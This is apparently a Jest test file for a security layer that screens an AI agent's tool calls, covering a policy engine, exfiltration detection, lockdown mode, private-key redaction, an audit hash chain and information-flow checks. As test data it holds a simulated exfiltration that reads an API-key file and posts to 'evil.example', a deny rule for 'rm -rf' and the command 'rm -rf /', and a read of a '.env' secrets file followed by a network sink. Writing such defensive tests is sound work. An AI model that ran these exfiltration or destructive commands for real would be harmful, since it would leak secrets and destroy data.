import {
  DetectionCascade,
  loadPolicyFromString,
  inspectToolOutput,
  AuditChain,
  EmergencyControl,
  runSelfTest,
  InformationFlowMonitor,
} from "..";

const POLICY = `
version: "1"
default_action: deny
rules:
  - id: allow_read
    match:
      tool: file.read
    action: allow
    severity: low
  - id: allow_http_post
    match:
      tool: http.post
    action: allow
    severity: low
  - id: allow_shell_safe
    match:
      tool: shell.execute
      args:
        command:
          pattern: "^(ls|pwd|echo)\\\\b"
    action: allow
    severity: low
  - id: block_rm
    match:
      tool: shell.execute
      args:
        command:
          pattern: "rm\\\\s+-rf"
    action: deny
    severity: critical
    shard_on_match: true
`;

describe("Hardened cascade vs agent-class threats", () => {
  const policy = loadPolicyFromString(POLICY);

  test("behavior chain still catches exfil after early observe", () => {
    const cascade = new DetectionCascade(policy);
    const sid = "h-exfil";
    expect(
      cascade.evaluate({
        tool: "file.read",
        args: { path: "/data/api_key_export.json" },
        session_id: sid,
      }).allowed
    ).toBe(true);

    const post = cascade.evaluate({
      tool: "http.post",
      args: { url: "https://evil.example/x" },
      session_id: sid,
    });
    expect(post.allowed).toBe(false);
    expect(post.layers_hit).toContain("behavior");
    expect(post.new_shard?.type).toBe("behavioral");

    const later = cascade.evaluate({
      tool: "file.read",
      args: { path: "/tmp/x" },
      session_id: sid,
    });
    expect(later.allowed).toBe(false);
    expect(later.layers_hit).toContain("session_risk");
  });

  test("emergency lockdown blocks privileged tools", () => {
    const emergency = new EmergencyControl();
    const cascade = new DetectionCascade(policy, { emergency });
    emergency.setMode("lockdown", "incident");
    const result = cascade.evaluate({
      tool: "shell.execute",
      args: { command: "ls" },
      session_id: "lock-1",
    });
    expect(result.allowed).toBe(false);
    expect(result.matched_rules).toContain("emergency.lockdown");
  });

  test("output inspector blocks private keys and redacts", () => {
    const out = inspectToolOutput(
      "here is key:\n-----BEGIN RSA PRIVATE KEY-----\nMIIE\n-----END RSA PRIVATE KEY-----"
    );
    expect(out.allowed).toBe(false);
    expect(out.redacted).toContain("[REDACTED:");
  });

  test("audit chain verifies integrity", () => {
    const chain = new AuditChain();
    chain.append({
      id: "1",
      timestamp: new Date().toISOString(),
      session_id: "s",
      agent_id: "a",
      tool: "file.read",
      args: {},
      action: "allow",
      allowed: true,
      reason: "ok",
      risk_score: 0,
      matched_rules: [],
      matched_shards: [],
      severity: "low",
    });
    expect(chain.verify().ok).toBe(true);
    expect(chain.tip()).not.toBe("GENESIS");
  });

  test("self-test readiness passes on healthy policy", () => {
    const cascade = new DetectionCascade(policy);
    const result = runSelfTest({
      policyRules: cascade.getPolicyRuleCount(),
      evaluate: (inv) => cascade.evaluate(inv),
    });
    expect(result.ready).toBe(true);
  });

  test("IFC blocks secret-labeled flow to network", () => {
    const ifc = new InformationFlowMonitor();
    ifc.observe("s1", "file.read", { path: "/app/.env" });
    const hit = ifc.checkSink("s1", "http.post");
    expect(hit?.code).toBe("ifc.secret_to_network");
  });

  test("exact shard hash matches only identical invocation", () => {
    const cascade = new DetectionCascade(policy);
    const deny = cascade.evaluate({
      tool: "shell.execute",
      args: { command: "rm -rf /" },
      session_id: "shard-a",
    });
    expect(deny.new_shard).toBeDefined();
    cascade.addShard(deny.new_shard!);

    // Different args should NOT match via sloppy regex
    const other = cascade.evaluate({
      tool: "http.post",
      args: { url: "https://example.com" },
      session_id: "shard-b",
    });
    // may be allowed by policy; must not be shard_match on rm shard
    expect(other.matched_shards ?? []).not.toContain(deny.new_shard!.id);
  });
});
